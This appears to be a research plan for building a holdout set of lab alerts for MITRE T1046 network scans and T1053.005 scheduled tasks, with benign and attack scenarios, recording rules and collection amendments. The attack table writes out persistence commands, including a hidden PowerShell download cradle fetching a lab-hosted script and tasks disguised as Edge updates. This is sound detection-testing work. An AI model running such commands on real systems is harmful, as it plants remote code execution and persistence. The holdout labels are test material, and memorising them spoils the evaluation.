# Holdout scenarios: T1046 and T1053.005

Plan for collecting the holdout set (ADR-020: primary configurations
`full_pipeline_no_rule` and `full_pipeline_agentic_no_rule`; ablation
`full_pipeline` and `full_pipeline_agentic`; plus B2). Written on 2026-12-14,
before any holdout alert existed.

## Design rules

* **One playbook condition per scenario.** Every benign scenario matches one
  allowlist row in full. Every attack scenario breaks one named condition
  (or one named TP item) and nothing else, where the lab allows it.
* **Different from dev.** Other rows, other failed conditions, other ports,
  other times, other creating processes. Dev used: T1046 attacks from the DB
  audit source on a Tuesday before the window; T1046 benign inventory scans
  (.11 to .12, 3306/5432) and in-window DB audits (1433/3306); T1053.005
  benign runs of all five allowlist rows; T1053.005 attacks with a one-time
  local task, OnLogon/OnStartup tasks, a base64 registry task and an
  allowlisted name with a different action.
* **Authorization exists before the run.** Every benign scenario matches a
  row already in the playbook, so `authorization_recorded_after_run` is
  false and `label_confidence` is high (T1046 dev benign runs were medium).
* **No lab markers.** No Atomic Red Team tooling or paths, no technique IDs
  in task names, file names or command lines.
* **Times are UTC.** Vietnam is UTC+7. Inventory window Daily 12:00–16:30
  UTC = 19:00–23:30 in Vietnam. DB audit window Tue 15:45–16:00 UTC = Tue
  22:45–23:00 in Vietnam.
* **Check that an alert fired.** The lab's Suricata rules alert on some
  ports only (dev: 1433, 3306, 5432). After each run, confirm in Kibana that
  the alert exists and note its port. A scenario without an alert is dropped,
  not repeated with other parameters.
* **Clean up.** Delete each scheduled task after its alert is confirmed
  (`schtasks /delete /tn <name> /f`).

## T1046: network scan (Suricata)

Allowlist (PB-T1046 Step 4):

| Row | Source | Window (UTC) | Targets | Ports |
|---|---|---|---|---|
| Inventory scan | 192.168.75.11 `elk-siem` | Daily 12:00–16:30 | 192.168.75.0/24 | 1-1024, 1433, 1521, 3306, 5432, 5800 |
| Health-check | 192.168.75.11 `elk-siem` | 24/7 | 192.168.75.12 | 445, 3389 |
| DB audit, CR-2026-1208 | 192.168.75.12 `desktop-thonlnr` | Tue 15:45–16:00 | 192.168.75.11 | 22, 1433, 3306, 5432 |

### Benign (expected Close)

| ID | From → to | When (UTC) | Command | Matches |
|---|---|---|---|---|
| HB-N1 | .11 → .12 | any day 12:00–16:30 (not 15:xx, unlike dev) | `nmap -sT -p 1521,5800 192.168.75.12` | Inventory row, ports dev never used |
| HB-N2 | .11 → .1 | any day 12:00–16:30 | `nmap -sT -p 1433,1521 192.168.75.1` | Inventory row, another target in the /24 |
| HB-N3 | .12 → .11 | Tue 15:45–15:50 | `c:\tools\nmap\nmap.exe -sT -p 22,5432 192.168.75.11` | DB audit row, ports dev never used |
| HB-N4 (if an alert fires) | .11 → .12 | any time outside 12:00–16:30 | `nmap -sT -p 445,3389 192.168.75.12` | Health-check row (D4: allowed sensitive ports) |

### Attack (expected Escalate)

| ID | From → to | When (UTC) | Command | Breaks |
|---|---|---|---|---|
| HA-N1 | host .1 → .11 | any | `nmap -sT -p 1433,3306 192.168.75.11` from the Windows host (or `Test-NetConnection 192.168.75.11 -Port 1433`) | Source on no row (N-TP1) |
| HA-N2 | .11 → .12 | any day 02:00–04:00 | `nmap -sT -p 1433,5432 192.168.75.12` | Inventory window (health-check row does not cover these ports) |
| HA-N3 | .12 → .11 | Tue 15:52–15:58 | `c:\tools\nmap\nmap.exe -sT -p 1521 192.168.75.11` | DB audit ports: 1521 is outside the row |
| HA-N4 | .12 → .11 | Wed 15:45–16:00 | `c:\tools\nmap\nmap.exe -sT -p 1433,5432 192.168.75.11` | DB audit day (right time, wrong day) |
| HA-N5 (if an alert fires) | .11 → .12 | any day 12:00–16:30 | `nmap -sT -p 5900,6379,27017 192.168.75.12` | Inventory ports: outside the row's list |

HB-N3 and HA-N3 share the Tuesday window: run HB-N3 first, wait two
minutes, then HA-N3. Their alerts differ by port (22/5432 against 1521).

## T1053.005: scheduled task (Sysmon 1, `schtasks.exe`)

Allowlist (PB-T1053.005 Step 6):

| Task name | Action (`/tr`) | Schedule |
|---|---|---|
| `NightlyBackup` | `powershell.exe -File C:\Scripts\backup.ps1` | DAILY |
| `IT-LogonCleanup` | `powershell.exe -File C:\Scripts\logon_cleanup.ps1` | ONLOGON |
| `LogRotate` | `powershell.exe -File "C:\Program Files\LogRotate\rotate.ps1"` | DAILY |
| `PatchReboot` | `powershell.exe -File C:\Scripts\maintenance.ps1` | ONCE |
| `InventoryAgent` | `"C:\Program Files\InventoryAgent\invagent.exe"` | ONSTART |

The table has five rows and dev used all five, so the benign holdout
scenarios reuse the rows but change everything the allowlist does not fix:
creating process, account, start time, extra switches.

### Benign (expected Close): run from an elevated prompt (Run as administrator)

| ID | Shell | Command | Differs from dev by |
|---|---|---|---|
| HB-S1 | cmd.exe | `schtasks /create /tn NightlyBackup /tr "powershell.exe -File C:\Scripts\backup.ps1" /sc DAILY /st 03:30 /ru SYSTEM /f` | cmd parent, SYSTEM account, start time |
| HB-S2 | cmd.exe | `schtasks /create /tn InventoryAgent /tr "\"C:\Program Files\InventoryAgent\invagent.exe\"" /sc ONSTART /ru SYSTEM /rl HIGHEST /f` | cmd parent, highest run level |
| HB-S3 | cmd.exe | `schtasks /create /tn IT-LogonCleanup /tr "powershell.exe -File C:\Scripts\logon_cleanup.ps1" /sc ONLOGON /rl HIGHEST /f` | cmd parent |
| HB-S4 | PowerShell | `schtasks /create /tn LogRotate /tr 'powershell.exe -File \"C:\Program Files\LogRotate\rotate.ps1\"' /sc DAILY /st 23:15 /f` | start time, quoting |
| HB-S5 | cmd.exe | `schtasks /create /tn PatchReboot /tr "powershell.exe -File C:\Scripts\maintenance.ps1" /sc ONCE /sd 12/20/2026 /st 22:00 /ru SYSTEM /f` | date, time, account (use the victim's date format for `/sd`) |

### Attack (expected Escalate): run from a normal (non-elevated) prompt unless noted

| ID | Command | Breaks (PB-T1053.005 TP item) |
|---|---|---|
| HA-S1 | `schtasks /create /tn AdobeSyncHelper /tr "C:\Users\Public\Libraries\synchelper.exe" /sc ONLOGON /f` | Action in a user-writable directory |
| HA-S2 | `schtasks /create /tn MicrosoftEdgeUpdateTaskMachineUA2 /tr "C:\ProgramData\EdgeCache\msedgeupd.exe" /sc HOURLY /f` | Name impersonates a system task |
| HA-S3 | `schtasks /create /tn a91f3c7e2b /tr "powershell.exe -WindowStyle Hidden -File C:\ProgramData\cache\r.ps1" /sc MINUTE /mo 30 /f` | Random-looking name |
| HA-S4 | `schtasks /create /tn DiagnosticsRefresh /tr "powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://192.168.75.1:8000/a.ps1')" /sc DAILY /st 09:00 /f` | Download cradle |
| HA-S5 | `schtasks /create /tn LogRotate /tr "powershell.exe -File \"C:\Program Files\LogRotate\rotate.ps1\"" /sc ONLOGON /f` (elevated) | Allowlisted name and action, different schedule |
| HA-S6 | `schtasks /create /tn PatchReboot /tr "powershell.exe -File C:\Users\Public\maintenance.ps1" /sc ONCE /sd 12/21/2026 /st 21:00 /f` (elevated) | Allowlisted name and schedule, different action |
| HA-S7 | `schtasks /create /tn BackupVerify /tr "\"C:\Program Files\BackupVerify\verify.exe\"" /sc WEEKLY /d SUN /st 04:00 /f` (elevated) | Not on the allowlist and not created by an installer; nothing else suspicious (hard case, `label_confidence` medium) |

## Expected size

About 9 benign and 12 attack alerts if every scenario fires one alert;
T1046 scans that cover two alerting ports give two alerts each (as in dev).

## Recording

Export the alerts the same way as for dev and write
`data/ground_truth_holdout.jsonl` with the dev fields and `"split": "holdout"`,
using the scenario ID as `run_id` and the "Breaks" or "Matches" column as
`notes`. Do not share the file or the alerts with Claude before the freeze
and the holdout run.

## Known limits of this design

* Each scenario tests one playbook condition, and B2 implements exactly
  these conditions, so B2 is expected to score high by construction. The
  holdout measures how well each configuration applies the playbooks, not
  detection of attacks the playbooks do not describe. HA-S7 is the only case
  outside an explicit table condition.
* The alternative Close route of PB-T1053.005 (task created by an installer
  for an installed product) is not covered: it needs an installer that runs
  `schtasks.exe`, and B2 drops it (D1).
* A source IP with an unexpected hostname (T1046) is not covered: it would
  need renaming a lab host.
* The T1053.005 benign scenarios reuse the five allowlist rows that dev also
  used.
* The design was written by Claude knowing the dev results; it follows the
  playbook tables, not the configurations' observed weaknesses, but that
  knowledge cannot be removed.

## Amendments (recorded during collection, 2026-12-14 to 2026-12-16)

Made before the affected scenario was run:
* HA-S2, HA-S3, HA-S7: the T1053.005 EQL rule matches only onlogon/onstart/once/daily,
  so HOURLY/MINUTE/WEEKLY raise no alert. Changed to DAILY (HA-S2 `/ri 60 /du 24:00`,
  HA-S3 `/ri 30 /du 24:00`, HA-S7 plain DAILY). TP item broken is unchanged. The rule
  gap is a detection-layer limitation.
* HA-N5: no enabled rule covers 5900/6379/27017. Changed to `nmap -sT -p 5810-5820
  192.168.75.12` (ET SCAN VNC 5800-5820, 5 SYN/60 s); still outside the inventory ports.
* HA-S1: run elevated (non-elevated ONLOGON creation is denied).
* HB-N3, HA-N3, HA-N4: `C:\tools\nmap` is a copy of the installed nmap folder.

During collection:
* HB-N1 (2026-12-14T13:46:58Z) ran outside labrun; logged afterwards with times from
  Suricata eve.json. Only 1521 alerted (5800 needs 5 SYN/60 s). Two files first exported
  with a dev time window (b01 alerts) were deleted before any use.
* HB-N2 (14:08:43Z): the Windows host drops nmap discovery probes, no port probe was sent,
  no alert. Re-run as HB-N2b with `-Pn`; source, target, time and ports unchanged.
* HB-N3 (Tue 2026-12-15T15:46:44Z) and HA-N3 (15:54:24Z) share the DB audit window;
  exported with non-overlapping windows split at HA-N3 start − 10 s.
* HB-N4 (2026-12-14T16:32:31Z, outside the inventory window): no alert. Dropped as designed.
* HA-N2 (Tue 2026-12-15T02:03:48Z), HA-N4 (Wed 2026-12-16T15:45:54Z).
* HB-S3: the command was also run once from PowerShell by mistake; kept the cmd.exe alert
  (`_2`), excluded the PowerShell one.
* HA-S1, HB-S5: parent process fields missing in the alert (only `process.parent.pid`;
  no parent executable, name or command line); kept.

Excluded files (data/holdout_excluded/): HA-N3 `_2` (same port 1521), HB-N3 `_2`
(same port 5432), HB-S3 (PowerShell run). Rule: one alert per run and port (T1046),
one per run (T1053.005); one decision is counted once.

Final holdout: 24 alerts (15 attack / 9 benign; T1046 8/4, T1053.005 7/5).
All alerts: T1046 rule e8aefbbb (created 2026-12-03T13:19:47Z), T1053.005 rule
b45f0907 (created 2026-12-04T08:34:15.436Z), workflow_status open.

Before the freeze, Claude read the fields printed by `scripts/check_holdout_files.py`
(time, addresses, port, rule, command line) and the parent process fields of the
T1053.005 alerts, to write `data/ground_truth_holdout.jsonl` and this section. No
pipeline code, prompt or playbook changed after commit 90cc1d6, which was made before
the first holdout run; the freeze commit adds only data and documentation.
